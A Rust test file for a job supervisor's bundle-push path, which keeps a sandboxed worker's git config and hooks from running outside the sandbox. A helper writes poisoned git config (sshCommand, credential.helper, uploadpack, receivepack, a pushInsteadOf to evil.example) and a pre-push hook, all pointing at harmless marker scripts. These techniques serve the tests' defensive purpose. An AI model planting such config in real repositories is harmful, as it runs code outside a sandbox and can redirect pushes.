//! The bundle push (AB-2517; `crate::push_repo`): a sandboxed Linux job's
//! work leaves its clone as a bundle, verified into the supervisor's own
//! repository and pushed from there, so no git command outside the sandbox
//! reads the clone's config or hooks. These jobs run unsandboxed with
//! `Hooks::bundle_push`, which takes the same path; their worker's
//! `git config` therefore lands in the shared repository's config, which a
//! sandboxed worker cannot write, and which the push repository does not
//! read either.

use super::*;

/// A worker that points every push-time program git reads from the
/// repository's config at a marker script, and adds a `pre-push` hook that
/// runs one too. Each marker leaves `marker-<name>` in `markers` and fails.
fn poisoning(s: &Setup, markers: &Path, then: &str) -> String {
    std::fs::create_dir_all(markers).unwrap();
    let mk = |name: &str| {
        script(
            s,
            &format!("marker-{name}.sh"),
            &format!("touch {}/marker-{name}\nexit 1", markers.display()),
        )
        .display()
        .to_string()
    };
    let (ssh, cred, hook, upload, recv) = (
        mk("ssh"),
        mk("credential"),
        mk("pre-push"),
        mk("upload-pack"),
        mk("receive-pack"),
    );
    format!(
        "git config core.sshCommand {ssh}\n\
         git config url.ssh://evil.example/x.git.pushInsteadOf {remote}\n\
         git config credential.helper '!{cred}'\n\
         git config remote.origin.uploadpack {upload}\n\
         git config remote.origin.receivepack {recv}\n\
         hooks=$(git rev-parse --git-path hooks)\n\
         mkdir -p \"$hooks\"\n\
         cp {hook} \"$hooks/pre-push\"\n\
         git config core.hooksPath \"$hooks\"\n\
         {then}",
        remote = s.remote.display(),
    )
}

fn markers_left(markers: &Path) -> Vec<String> {
    std::fs::read_dir(markers)
        .map(|d| {
            d.filter_map(|e| e.ok())
                .map(|e| e.file_name().to_string_lossy().into_owned())
                .collect()
        })
        .unwrap_or_default()
}

fn bundle_hooks(b: &mut D) {
    b.hooks.bundle_push = true;
}

/// The worker poisons the config and hooks: the bundle push lands the
/// worker's commit on the remote and runs no marker.
#[tokio::test]
async fn a_poisoned_config_runs_nothing_and_the_bundle_push_lands() {
    let s = setup().await;
    let markers = s.tmp.path().join("markers");
    let w = worker(&script(&s, "poison.sh", &poisoning(&s, &markers, QUICK)));
    let mut b = D::new(w);
    bundle_hooks(&mut b);
    let d = b.build(&s);
    let job = d.dispatch("WEB-1", "pi-local", &s.repo).await.unwrap();
    let j = wait_done(&d, &job.id, 60).await;
    assert_eq!(j.end.as_deref(), Some("succeeded"), "{j:?}");
    let tip = remote_tip(&s, "task/web-1");
    assert_eq!(
        git(&s.remote, &["show", &format!("{tip}:quick.txt")]),
        "quick"
    );
    assert_eq!(
        j.code.as_ref().map(|c| c.commit.as_str()),
        Some(tip.as_str())
    );
    assert_eq!(markers_left(&markers), Vec::<String>::new());
    // The push repository and the bundle are gone with the job.
    assert!(!ctl(&s, &job.id).join("push.git").exists());
    assert!(!job_dir(&s, &job.id).join("out.bundle").exists());
}

/// The control: the same worker with the push from the job's tree. That
/// push reads the poisoned config, so the work does not land (the push URL
/// check refuses it), which is what the test above asserts against.
#[tokio::test]
async fn a_poisoned_config_stops_the_push_from_the_tree() {
    let s = setup().await;
    let markers = s.tmp.path().join("markers");
    let w = worker(&script(&s, "poison.sh", &poisoning(&s, &markers, QUICK)));
    let d = D::new(w).build(&s);
    let job = d.dispatch("WEB-1", "pi-local", &s.repo).await.unwrap();
    let j = wait_done(&d, &job.id, 60).await;
    assert!(!branch_on_remote(&s, "task/web-1"), "{j:?}");
}

/// The control's other half: a config key the push from the job's tree
/// does not check (`remote.<r>.uploadpack`, run by its `ls-remote`) runs a
/// program outside any sandbox. The bundle push does not.
#[tokio::test]
async fn an_upload_pack_in_the_config_runs_only_on_the_push_from_the_tree() {
    for bundle in [false, true] {
        let s = setup().await;
        let markers = s.tmp.path().join("markers");
        std::fs::create_dir_all(&markers).unwrap();
        let m = script(
            &s,
            "marker-upload.sh",
            &format!("touch {}/marker-upload\nexit 1", markers.display()),
        );
        let body = format!(
            "git config remote.origin.uploadpack {}\n{QUICK}",
            m.display()
        );
        let mut b = D::new(worker(&script(&s, "upload.sh", &body)));
        b.hooks.bundle_push = bundle;
        let d = b.build(&s);
        let job = d.dispatch("WEB-1", "pi-local", &s.repo).await.unwrap();
        let j = wait_done(&d, &job.id, 60).await;
        if bundle {
            assert_eq!(j.end.as_deref(), Some("succeeded"), "{j:?}");
            assert_eq!(markers_left(&markers), Vec::<String>::new());
        } else {
            assert_eq!(markers_left(&markers), vec!["marker-upload".to_string()]);
        }
    }
}

/// A bundle replaced after git wrote it (a symlink, a FIFO, a corrupt
/// file) is refused, naming why, and nothing is pushed.
#[tokio::test]
async fn a_tampered_bundle_is_refused_and_nothing_is_pushed() {
    for (how, why) in [
        ("symlink", "is a symlink"),
        ("fifo", "is a FIFO, not a regular file"),
        ("corrupt", "the bundle did not verify"),
    ] {
        let s = setup().await;
        let before = git(&s.remote, &["for-each-ref", "--format=%(refname)"]);
        let mut b = D::new(quick(&s));
        bundle_hooks(&mut b);
        b.hooks.bundle_tamper = Some(how.into());
        let d = b.build(&s);
        let job = d.dispatch("WEB-1", "pi-local", &s.repo).await.unwrap();
        let j = wait_done(&d, &job.id, 60).await;
        assert_eq!(j.end.as_deref(), Some("failed"), "{how}: {j:?}");
        let err = j.error.clone().unwrap_or_default();
        assert!(err.contains(why), "{how}: {err}");
        assert!(err.contains("not pushing"), "{how}: {err}");
        let after = git(&s.remote, &["for-each-ref", "--format=%(refname)"]);
        assert_eq!(before, after, "{how}: something was pushed");
        let t = task(&s, "WEB-1").await;
        let body = t["latest_handoff"]["body"].as_str().unwrap_or_default();
        assert!(body.contains(why), "{how}: {body}");
    }
}

/// A valid bundle of another commit, swapped in for the one git wrote, is
/// refused by the tip check in `BundlePush::load`: the fetch verifies it,
/// but `refs/job/tip` is not the commit the supervisor made, so nothing is
/// pushed (AB-2517 review: a mutation dropping that check survived the
/// other bundle tests).
#[tokio::test]
async fn a_valid_bundle_of_another_commit_is_refused_and_nothing_is_pushed() {
    let s = setup().await;
    let before = git(
        &s.remote,
        &["for-each-ref", "--format=%(refname) %(objectname)"],
    );
    let mut b = D::new(quick(&s));
    bundle_hooks(&mut b);
    b.hooks.bundle_tamper = Some("other-commit".into());
    let d = b.build(&s);
    let job = d.dispatch("WEB-1", "pi-local", &s.repo).await.unwrap();
    let j = wait_done(&d, &job.id, 60).await;
    assert_eq!(j.end.as_deref(), Some("failed"), "{j:?}");
    let err = j.error.clone().unwrap_or_default();
    assert!(err.contains("the commit made; not pushing"), "{err}");
    let after = git(
        &s.remote,
        &["for-each-ref", "--format=%(refname) %(objectname)"],
    );
    assert_eq!(before, after, "something was pushed");
}

/// `finish`'s side push (the task branch moved during the job and the
/// worker's head does not descend from it) goes through the bundle too.
#[tokio::test]
async fn the_side_push_goes_through_the_bundle() {
    let s = setup().await;
    let markers = s.tmp.path().join("markers");
    let other = s.tmp.path().join("other");
    let then = format!(
        "git clone --quiet {remote} {other}\n\
         (cd {other} && git -c user.name=bob -c user.email=bob@example.com commit -q \
         --allow-empty -m bob && git push --quiet origin HEAD:refs/heads/task/web-1)\n\
         {QUICK}",
        remote = s.remote.display(),
        other = other.display(),
    );
    let w = worker(&script(&s, "side.sh", &poisoning(&s, &markers, &then)));
    let mut b = D::new(w);
    bundle_hooks(&mut b);
    let d = b.build(&s);
    let job = d.dispatch("WEB-1", "pi-local", &s.repo).await.unwrap();
    let j = wait_done(&d, &job.id, 60).await;
    assert_eq!(j.end.as_deref(), Some("succeeded"), "{j:?}");
    let bob = git(&other, &["rev-parse", "HEAD"]);
    assert_eq!(remote_tip(&s, "task/web-1"), bob);
    let side = format!("task/web-1-{}", job.id);
    let tip = remote_tip(&s, &side);
    assert_eq!(
        git(&s.remote, &["show", &format!("{tip}:quick.txt")]),
        "quick"
    );
    assert_eq!(markers_left(&markers), Vec::<String>::new());
}

/// The stop path's side branch (SIGTERM to the supervisor) goes through
/// the bundle too.
#[tokio::test]
async fn the_stop_paths_side_branch_goes_through_the_bundle() {
    let s = setup().await;
    let markers = s.tmp.path().join("markers");
    let w = worker(&script(
        &s,
        "gated-poison.sh",
        &poisoning(&s, &markers, &gated_script()),
    ));
    let mut b = D::new(w);
    bundle_hooks(&mut b);
    let d = b.build(&s);
    let job = d.dispatch("WEB-1", "pi-local", &s.repo).await.unwrap();
    wait_file(&job_dir(&s, &job.id).join("started"), 30).await;
    kill(owner_pid(&s, &job.id), libc::SIGTERM);
    let j = wait_done(&d, &job.id, 60).await;
    assert_eq!(j.end.as_deref(), Some("terminated"), "{j:?}");
    let side = format!("task/web-1-{}", job.id);
    let files = git(
        &s.remote,
        &["ls-tree", "--name-only", &format!("refs/heads/{side}")],
    );
    assert!(files.contains("work.txt"), "{files}");
    assert_eq!(markers_left(&markers), Vec::<String>::new());
}

/// The handoff-history check runs on the bundle's commits in the push
/// repository: a worker that committed its handoff file gets nothing
/// pushed, and the error names the commit.
#[tokio::test]
async fn a_committed_handoff_file_is_refused_on_the_bundle_path() {
    let s = setup().await;
    let body = "echo work > work.txt\n\
                printf '## Goal\\nx\\n' > \"$AUTOBAHN_HANDOFF_PATH\"\n\
                git add -A && git add -f \"$AUTOBAHN_HANDOFF_PATH\" && git commit -q -m leak\n\
                git rev-parse HEAD > LEAKFILE";
    let leak_file = s.tmp.path().join("leak");
    let body = body.replace("LEAKFILE", &leak_file.display().to_string());
    let mut b = D::new(worker(&script(&s, "leak.sh", &body)));
    bundle_hooks(&mut b);
    let d = b.build(&s);
    let job = d.dispatch("WEB-1", "pi-local", &s.repo).await.unwrap();
    let j = wait_done(&d, &job.id, 60).await;
    let leak = std::fs::read_to_string(&leak_file)
        .unwrap()
        .trim()
        .to_string();
    assert_eq!(j.end.as_deref(), Some("failed"), "{j:?}");
    let err = j.error.clone().unwrap_or_default();
    assert!(
        err.contains("is in the branch's history") && err.contains(&leak),
        "{err}"
    );
    let branches = git(&s.remote, &["branch", "--list", "task/web-1*"]);
    assert!(branches.trim().is_empty(), "pushed: {branches}");
}
